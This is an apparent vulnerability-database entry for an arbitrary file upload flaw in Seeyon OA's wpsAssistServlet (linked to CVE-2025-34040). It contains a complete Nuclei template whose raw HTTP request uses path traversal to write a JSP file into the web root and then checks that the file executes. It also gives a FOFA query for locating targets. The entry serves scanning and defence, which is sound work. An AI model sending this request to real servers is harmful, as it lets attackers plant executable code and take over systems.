---
title: 'seeyon-oa-sp2-file-upload: Seeyon OA wpsAssistServlet - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Seeyon OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-sp2-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/GgdPNnrs2XpKl1o5hR-pChEfXWIj9gWS9iwiO24N4_0E-h28cXhgDe_L8nSVaVCuJYljJ7FPMZhZHwYHClH1oRqFeL3VheYslkF93xm7gZ_Pj474VvahDrva_7GQLg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-sp2-file-upload.yaml
- https://www.exploit-db.com/exploits/52490
- https://vulncheck.com/advisories/zhiyuan-oa-system-path-traversal-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34040
- https://github.com/advisories/GHSA-mxx7-67f4-p53j
- https://service.seeyon.com/patchtools/tp.html
- https://www.cnblogs.com/pursue-security/p/17677130.html
- https://cve.imfht.com/detail/CVE-2025-34040
- https://blog.csdn.net/Dalian0/article/details/121125395
- https://x.threatbook.com/v5/article?threatInfoID=54868
---

# seeyon-oa-sp2-file-upload: Seeyon OA wpsAssistServlet - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GgdPNnrs2XpKl1o5hR-pChEfXWIj9gWS9iwiO24N4_0E-h28cXhgDe_L8nSVaVCuJYljJ7FPMZhZHwYHClH1oRqFeL3VheYslkF93xm7gZ_Pj474VvahDrva_7GQLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file upload vulnerability in the Seeyon OA wpsAssistServlet interface. Through the vulnerability, an attacker can send a specific request packet to upload malicious files and obtain server permissions.

## PoC

```yaml
id: seeyon-oa-sp2-file-upload

info:
  name: Seeyon OA wpsAssistServlet - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    There is an arbitrary file upload vulnerability in the Seeyon OA wpsAssistServlet interface. Through the vulnerability, an attacker can send a specific request packet to upload malicious files and obtain server permissions.
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="致远互联-OA" && title="V8.0SP2"
  tags: seeyon,oa,file-upload,intrusive,vuln
variables:
  filename: "{{rand_base(6)}}"
  string: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /seeyon/wpsAssistServlet?flag=save&realFileType=../../../../ApacheJetspeed/webapps/ROOT/{{filename}}.jsp&fileId=2 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=59229605f98b8cf290a7b8908b34616b
        Accept-Encoding: gzip

        --59229605f98b8cf290a7b8908b34616b
        Content-Disposition: form-data; name="upload"; filename="{{filename}}.xls"
        Content-Type: application/vnd.ms-excel

        <% out.println("{{string}}");%>
        --59229605f98b8cf290a7b8908b34616b--
      - |
        GET /{{filename}}.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - '"success":'

      - type: word
        part: body_2
        words:
          - '{{string}}'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203aa3564b45f88103203294ccf1f00042faf039a787ab8de1be6ad3318e6e41d7022100fc9f75934b3f69d5579694944a4774b17605edb7a49e1921bc336e759e5080dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-oa-sp2-file-upload-seeyon-oa-wpsassistservlet-arbitrary-file-upload.yaml`](../../pocs/2025/2025_seeyon-oa-sp2-file-upload-seeyon-oa-wpsassistservlet-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-sp2-file-upload.yaml
- https://www.exploit-db.com/exploits/52490
- https://vulncheck.com/advisories/zhiyuan-oa-system-path-traversal-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34040
- https://github.com/advisories/GHSA-mxx7-67f4-p53j
- https://service.seeyon.com/patchtools/tp.html
- https://www.cnblogs.com/pursue-security/p/17677130.html
- https://cve.imfht.com/detail/CVE-2025-34040
- https://blog.csdn.net/Dalian0/article/details/121125395
- https://x.threatbook.com/v5/article?threatInfoID=54868
